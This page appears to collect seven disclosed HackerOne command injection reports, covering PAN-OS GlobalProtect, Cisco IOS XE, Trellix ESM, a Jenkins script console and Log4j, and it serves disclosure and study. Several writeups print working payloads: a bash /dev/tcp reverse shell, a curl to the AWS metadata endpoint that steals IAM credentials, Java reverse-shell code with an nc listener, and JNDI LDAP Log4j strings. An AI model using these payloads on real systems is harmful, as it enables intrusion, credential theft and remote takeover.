---
title: "Command Injection"
description: "7 disclosed Command Injection reports."
sidebar:
  order: 9
  badge:
    text: "7"
---

**7** disclosed reports classified as **Command Injection**.

Severity breakdown: <span class="sev sev-critical">critical</span> 7

### [GlobalProtect - OS Command Injection #█████████](https://hackerone.com/reports/2468496)

<span class="sev sev-critical">critical</span> **U.S. Dept Of Defense** by 0xr2r · HackerOne · disclosed 2026-01-12 · CVE-2024-3400

A command injection vulnerability was discovered in the GlobalProtect feature of Palo Alto Networks PAN-OS software for specific PAN-OS versions and distinct feature configurations. This vulnerability could have enabled an unauthenticated attacker to execute arbitrary code with root privileges on the firewall. Cloud NGFW, Panorama appliances, and Prisma Access were not impacted by this vulnerability.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
**Description:**
A command injection vulnerability in the GlobalProtect feature of Palo Alto Networks PAN-OS software for specific PAN-OS versions and distinct feature configurations may enable an unauthenticated attacker to execute arbitrary code with root privileges on the firewall.Cloud NGFW, Panorama appliances, and Prisma Access are not impacted by this vulnerability.



## References
    - https://labs.watchtowr.com/palo-alto-putting-the-protecc-in-globalprotect-CVE-2024-3400/
    - https://attackerkb.com/topics/SSTk336Tmf/cve-2024-3400/rapid7-analysis
    - https://nvd.nist.gov/vuln/detail/CVE-2024-3400

## Impact

GlobalProtect - OS Command Injection

## System Host(s)
██████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
#poc


CVE-2024-3400 Palo Alto OS Command Injection

send this HTTP request:


██████

you will create hellome1337.txt file on the server with root access

now if you try to access the files you should receive 403 insted of 404

███

More Info :
https://github.com/h4x0r-dz/CVE-2024-3400?tab=readme-ov-file
 https://attackerkb.com/topics/SSTk336Tmf/cve-2024-3400/rapid7-analysis https://labs.watchtowr.com/palo-alto-putting-the-protecc-in-globalprotect-cve-2024-3400/
```

</details>

---

### [Middleware Authentication Bypass on IBM Portal](https://hackerone.com/reports/3088290)

<span class="sev sev-critical">critical</span> **IBM** by muhammadwaseem3 · HackerOne · disclosed 2025-05-02 · CVE-2025-29927

The vulnerability of middleware authentication bypass on the IBM Portal endpoint was reported, analyzed, and remediated. The discovery was reported by an external researcher.

---

### [Cisco IOS XE instance at ████ vulnerable to CVE-██████](https://hackerone.com/reports/2778350)

<span class="sev sev-critical">critical</span> **MTN Group** by odaysec · HackerOne · disclosed 2025-02-19 · CVE-2023-20198, CVE-2023-20273

A vulnerability was discovered in a Cisco IOS XE instance that allowed bypassing authentication to reach a web endpoint and execute arbitrary Cisco IOS commands or make configuration changes with Privilege 15 privileges. The vulnerability was characterized by improper path validation to bypass filtering and access the webui_wsma_http endpoint. Further exploitation leveraged another vulnerability to escalate to the underlying Linux OS root user.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
## Summary:
CVE-███████ is characterized by improper path validation to bypass Nginx filtering to reach the webui_wsma_http web endpoint without requiring authentication. By bypassing authentication to the endpoint, an attacker can execute arbitrary Cisco IOS commands or issue configuration changes with Privilege 15 privileges. Further attacks involved exploitation of CVE-2023-20273 to escalate to the underlying Linux OS root user to facilitate implantation.

This PoC exploits CVE-█████████ to leverage two different XML SOAP endpoints:
The vulnerability check, config, and command execution options all target the `cisco:wsma-exec` SOAP endpoint to insert commands into the `execCLI` element tag.
The add user option targets the `cisco:wsma-config` SOAP endpoint to issue a configuration change and add the Privilege 15 account. This endpoint could be [ab]used to make other configuration changes, but thats outside the scope of this PoC.

## Proof On Concepts :
See below for an example request that bypasses authentication on vulnerable instances of IOS-XE. This POC creates a user named baduser with privilege level 15. Let’s dig into the details.
{F3672631}

  1. Sign in as any user ███ query
  1. Visit Searchbar and Search Query ██████████: "MTN Innovation Centre"`
  1. Found domain owned by MTN Cameroon as `███`
  1. Intercept url to burp-suite and sent to repeater
  1. Sent to intruder and Set up the [exploits here](█████████)
  1. Run exploits bellow command 

ʼʼʼbash
exploit.py -t ████ -c

Testing for vulnerability
Target IP:      █████
Target URL:     █████████
Vulnerable:     True
IOS Ver:        ISR4331/K9 europ-constantia-2 IOS 16.6 Cisco IOS Software [Everest], ISR Software (X86_64_LINUX_IOSD-UNIVERSALK9-M), Version 16.6.4, RELEASE SOFTWARE (fc3)

Done.
ʼʼʼ
ʼʼʼbash
exploit.py -t █████ -g

Selected Target:        ██████
Running in Exec Mode
Executing Command:      sh run

Sending exploit to target URL:  █████

Building configuration...
Current configuration : 17326 bytes
ʼʼʼ
ʼʼʼbash
enable secret 5 $1$vF3Q$wplcifyib3DUyzbgcUGe/1
enable password 7 1214041E1E
snmp-server trap-source GigabitEthernet0/0/0.3029
snmp-server source-interface informs GigabitEthernet0/0/0.3029
snmp-server contact ████ ██████
ʼʼʼ
and you can see all the sensitive for configuration was exposed

{F3672637}

{F3672640}

{F3672642}


## Supporting Material/References:
  * [Cisco Advisory](███████)
  * [horizon3ai CVE-██████ research](██████████)
  * [horizon3ai CVE-██████ PoC](██████)
  * [LeakIX CVE-2023-20273 PoC](██████████)

## Impact

Cisco is providing an update for the ongoing investigation into observed exploitation of the web UI feature in Cisco IOS XE Software. We are updating the list of fixed releases and adding the Software Checker. Our investigation has determined that the actors exploited two previously unknown issues. The attacker first exploited CVE-█████ to gain initial access and issued a privilege 15 command to create a local user and password combination. This allowed the user to log in with normal user access. The attacker then exploited another component of the web UI feature, leveraging the new local user to elevate privilege to root and write the implant to the file system.
```

</details>

---

### [Unauthenticated Path Traversal and Command Injection in Trellix Enterprise Security Manager 11.6.10](https://hackerone.com/reports/2817658)

<span class="sev sev-critical">critical</span> **Trellix** by r4v · HackerOne · disclosed 2025-01-12

A critical vulnerability was identified in Trellix Enterprise Security Manager (ESM) version 11.6.10. The vulnerability allowed unauthenticated access to internal API endpoints through path traversal and enabled remote code execution via command injection. The issue stemmed from insecure AJP proxy configuration and lack of input validation. The vulnerability has been confirmed on the publicly available trial version.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
**Product:** Trellix Enterprise Security Manager (ESM)

**Version Tested:** 11.6.10

**Source:** Publicly available trial version from [Trellix Trials](https://www.trellix.com/downloads/trials/?selectedTab=siem) — "Trellix Enterprise Security Manager, Event Receiver & Log Manager VM for SIEM v11.6.10."

**Potentially Affected Versions:** Latest version could also be vulnerable

**Vulnerability Type:** Path Traversal, Command Injection

**Severity:** Critical

---

## Summary:
A critical vulnerability in Trellix Enterprise Security Manager (ESM) version 11.6.10 allows **unauthenticated** access to the internal `Snowservice` API and enables remote code execution through command injection, executed as the root user. This vulnerability results from multiple flaws in the application's design and configuration, including improper handling of path traversal, insecure forwarding to an AJP backend without adequate validation, and lack of authentication for accessing internal API endpoints.

The root cause lies in the way the ESM forwards requests to the AJP service using `ProxyPass`, specifically configured as:

ʼʼʼapache
ProxyPass         /rs  ajp://localhost:8009/rs
ʼʼʼ

This configuration permits unintended external access to internal paths by leveraging the `..;/` traversal sequence, which bypasses typical directory restrictions. This technique is further explained in **Breaking Parser Logic: Take Your Path Normalization Off and Pop 0days Out** by Orange Tsai at Black Hat USA 2018 ([source](https://i.blackhat.com/us-18/Wed-August-8/us-18-Orange-Tsai-Breaking-Parser-Logic-Take-Your-Path-Normalization-Off-And-Pop-0days-Out-2.pdf)). The `..;/` sequence bypasses common path validation checks, making it possible to access restricted internal APIs. Combined with command injection vulnerabilities, this leads to a critical security risk.

---

## Product reports - releases affected:
Wherever possible, please test against the latest released version.
  * Tested on Trellix Enterprise Security Manager version 11.6.10 (Linux)
  * Other versions may also be affected (please verify)

---

## Website reports - browsers verified in:
Please provide the full URL.
  * Tested via HTTP requests (no specific browser required)

---

## Steps to reproduce:
1. Access the `/rs/..;/Snowservice/SnowflexAdminServices/CreateNode` endpoint without authentication to confirm unauthenticated access.
2. Submit a request to the `CreateNode` endpoint to verify unauthorized path traversal access to the internal API.
3. Exploit command injection via the `ManageNode` endpoint to execute commands with root privileges.

### Step 1: Unauthenticated API Access via Path Traversal

The following request demonstrates unauthenticated access to the internal API:

#### Request Example:
ʼʼʼhttp
POST /rs/..;/Snowservice/SnowflexAdminServices/CreateNode HTTP/1.0
Host: [ESM IP]
Accept: application/json
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.59 Safari/537.36
Content-Length: 118

{
    "serverName": "test132", 
    "ip": "127.0.0.1",
    "port": "1212",
    "peerPort": "1210"
}
ʼʼʼ

### Step 2: Remote Code Execution via Command Injection with Root Privileges

The following command injection payload in the `name` parameter provides remote root access:

#### Request Example:
ʼʼʼhttp
POST /rs/..;/Snowservice/SnowflexAdminServices/ManageNode HTTP/1.0
Host: [ESM IP]
Accept: application/json
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.59 Safari/537.36
Content-Length: 186

{
    "serverName": "test132",
    "processes": [
        {
            "name": "`bash -i >& /dev/tcp/[Attacker IP]/2137 0>&1`", 
            "signal": "Restart"
        }
    ]
}
ʼʼʼ

This payload opens a reverse shell to the attacker’s machine, providing root access and full control over the system.

---

## Supporting material/references:
* **Screenshot 1**: screenshot.png - This screenshot shows the HTTP request used to exploit the command injection vulnerability and the reverse shell connection received by the attacker.
* **Screenshot 2**: screenshot2.png - This screenshot displays the process list on the compromised system, showing the injected command being executed as root. It also shows the whole command executed.

---

## Impact

Exploiting this vulnerability allows an attacker to:
- Gain **unauthenticated** access to internal API endpoints through path traversal.
- Execute arbitrary commands as root, compromising the system entirely.

The impact of this vulnerability is rated **Critical** due to the combination of unauthenticated path traversal, insecure proxy forwarding, and command injection.

---

## Recommendations

1. **Secure AJP Proxy Configuration**
   - Review and restrict `ProxyPass` configurations. Ensure that internal paths are only accessible from trusted sources and prevent external access.
   - Avoid using ambiguous path traversal characters like `..;/` by implementing additional path validation for all forwarded requests.

2. **Path Validation and Access Control**
   - Implement robust path validation to reject sequences like `..;/` that enable unauthorized access.
   - Ensure access controls are in place for internal APIs, blocking all unauthorized users and enforcing authentication.

3. **Command Injection Prevention**
   - Enforce strict input sanitization, especially for sensitive parameters like `name`. Reject special characters and command syntax in user inputs.
   - Implement whitelisting of acceptable commands and arguments to prevent arbitrary code execution.

4. **Principle of Least Privilege**
   - Avoid running the service as root to reduce potential damage if an exploit occurs.

---

## Impact Summary

This vulnerability in Trellix ESM 11.6.10 allows **unauthenticated** access to an internal API through path traversal enabled by insecure AJP forwarding and lacks input validation, permitting command injection with root execution. Confirmed on the publicly available trial version, this vulnerability likely affects other versions and requires urgent remediation.

---

## Note to Vendor

It is recommended that Trellix verify which versions of the software are affected by this vulnerability. This issue may not be limited to version 11.6.10 and could impact previous versions as well. A thorough review of historical versions is advised to assess the scope of this vulnerability and ensure proper patching across affected releases.

**Thank you for reviewing this report. I am available for any further questions or additional information.**

**Best Regards,**  
Rafal Gill (r4v)
```

</details>

---

### [Remote Code Execution and AWS IAM Credentials Exfiltration in https://████████/](https://hackerone.com/reports/2083771)

<span class="sev sev-critical">critical</span> **U.S. Dept Of Defense** by shuvam321 · HackerOne · disclosed 2024-12-18

The host https://██████/ had a vulnerability in the /jenkins/script directory that allowed users to execute system commands on the host. This could have led to the disclosure of AWS IAM credentials, which could have been used by an attacker to manage various AWS resources, create and delete resources, read and write data in AWS services, create and manage other IAM users and roles, access the AWS Management Console, and use the AWS Command Line Interface (CLI).

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
**Description:**
The host https://██████/ has /jenkins/script directory enabled that allows user to execute system command in the host.


## References
https://hackerone.com/reports/768266

## Impact

Attacker can use the IAM credentials to manage various AWS resources, create and delete resources, read and write data in AWS services,  create and manage other IAM users and roles, access the AWS Management Console, use the AWS Command Line Interface (CLI). In addition, attacker can obtain a reverse shell and takeover the vulnerable server.

## System Host(s)
█████

## Affected Product(s) and Version(s)


## CVE Numbers


## Steps to Reproduce
1. Go to https://███/jenkins/script and enter the following command and click on run. 

println "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/AmazonSSMRoleForInstancesQuickSetup".execute().text

ʼʼʼ
{
  "Code" : "Success",
  "LastUpdated" : "2023-07-25T15:06:03Z",
  "Type" : "AWS-HMAC",
  "AccessKeyId" : "[REDACTED]",
  "SecretAccessKey" : "[REDACTED]",
  "Token" : "[REDACTED]",
  "Expiration" : "2023-07-25T21:32:22Z"
}
ʼʼʼ

2. IAM Credentials will be disclosed.

3. To get a reverse shell use this command.

## In vulnerable host

ʼʼʼ
String host="your_server_ip";
int port=1337;
String cmd="bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
ʼʼʼ

## In your host 
ʼʼʼ
nc -nvlp 1337
ʼʼʼ

4. You will receive a reverse shell as user jenkins.


██████

## Suggested Mitigation/Remediation Actions
Restrict access to /jenkins/script directory.
```

</details>

---

### [Remote code injection in Log4j on  https://mymtn.mtncongo.net - CVE-2021-44228](https://hackerone.com/reports/1425565)

<span class="sev sev-critical">critical</span> **MTN Group** by renzi · HackerOne · disclosed 2024-08-24 · CVE-2021-44228

The website https://mymtn.mtncongo.net was vulnerable to remote code injection due to the CVE-2021-44228 vulnerability in the Log4j library. This critical vulnerability allowed for remote command execution.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
###Summary
Hello,

I would to like report this security flaw on https://mymtn.mtncongo.net. Using script nuclei i can found CVE-2021-44228. This is a critical issue cause as remote command execution. On my test i just retrive hostname of machine via nuclei script. (https://github.com/projectdiscovery/nuclei-templates/blob/master/cves/2021/CVE-2021-44228.yaml)

###Steps To Reproduce
How we can reproduce the issue;

1. run nuclei script via cmd; ./nuclei -u https://mymtn.mtncongo.net:8443  -t ../nuclei-templates/cves/2021/CVE-2021-44228.yaml

It will retrive the hostname of machine on output " [net]"

Like this;

ʼʼʼ`
[2021-12-14 03:38:05] [CVE-2021-44228] [http] [critical] https://mymtn.mtncongo.net:8443/?x=${jndi:ldap://${hostName}.c6s11oscca8f9pc2lrggcghbdgeyyyd66.interact.sh/a} [net]
ʼʼʼ`

###Mitigation
Update according the vendor and thecnical references..

###References
https://www.tenable.com/blog/cve-2021-44228-proof-of-concept-for-critical-apache-log4j-remote-code-execution-vulnerability
https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476

## Impact

Remote command execution
```

</details>

---

### [Remote code injection in Log4j on http://mtn1app.mtncameroon.net  - CVE-2021-44228](https://hackerone.com/reports/1425563)

<span class="sev sev-critical">critical</span> **MTN Group** by renzi · HackerOne · disclosed 2024-08-24 · CVE-2021-44228

The vulnerability CVE-2021-44228, a remote code injection flaw in Log4j, was discovered on the website http://mtn1app.mtncameroon.net. The vulnerability was confirmed to be present on the ports 8080 and 8443 of the website. The issue was demonstrated by retrieving the hostname of the affected machine using a nuclei script.

<details>
<summary>Full writeup (from GitHub mirror)</summary>

```text
###Summary
Hello,

I would to like report this security flaw on http://mtn1app.mtncameroon.net . Using script nuclei i can found CVE-2021-44228. This is a critical issue cause as remote command execution. On my test i just retrive hostname of machine via nuclei script. (https://github.com/projectdiscovery/nuclei-templates/blob/master/cves/2021/CVE-2021-44228.yaml)

###Steps To Reproduce
How we can reproduce the issue;

1. run nuclei script via cmd; ./nuclei -u http://mtn1app.mtncameroon.net:8080/ -t ../nuclei-templates/cves/2021/CVE-2021-44228.yaml

It will retrive the hostname of machine on output " lastic-co1-nodes1.mtnnigeria.net"

Like this;

ʼʼʼ`
http://mtn1app.mtncameroon.net:8080/?x=${jndi:ldap://${hostName}.c6s11oscca8f9pc2lrggcghbnjyyyybjg.interact.sh/a} [lastic-co1-nodes1.mtnnigeria.net]
ʼʼʼ`

This vulnerability is on port 8080 and 8443;

* http://mtn1app.mtncameroon.net:8080
* https://mtn1app.mtncameroon.net:8443



###Mitigation
Update according the vendor and thecnical references..

###References
https://www.tenable.com/blog/cve-2021-44228-proof-of-concept-for-critical-apache-log4j-remote-code-execution-vulnerability
https://discuss.elastic.co/t/apache-log4j2-remote-code-execution-rce-vulnerability-cve-2021-44228-esa-2021-31/291476

## Impact

Remote command execution
```

</details>

---
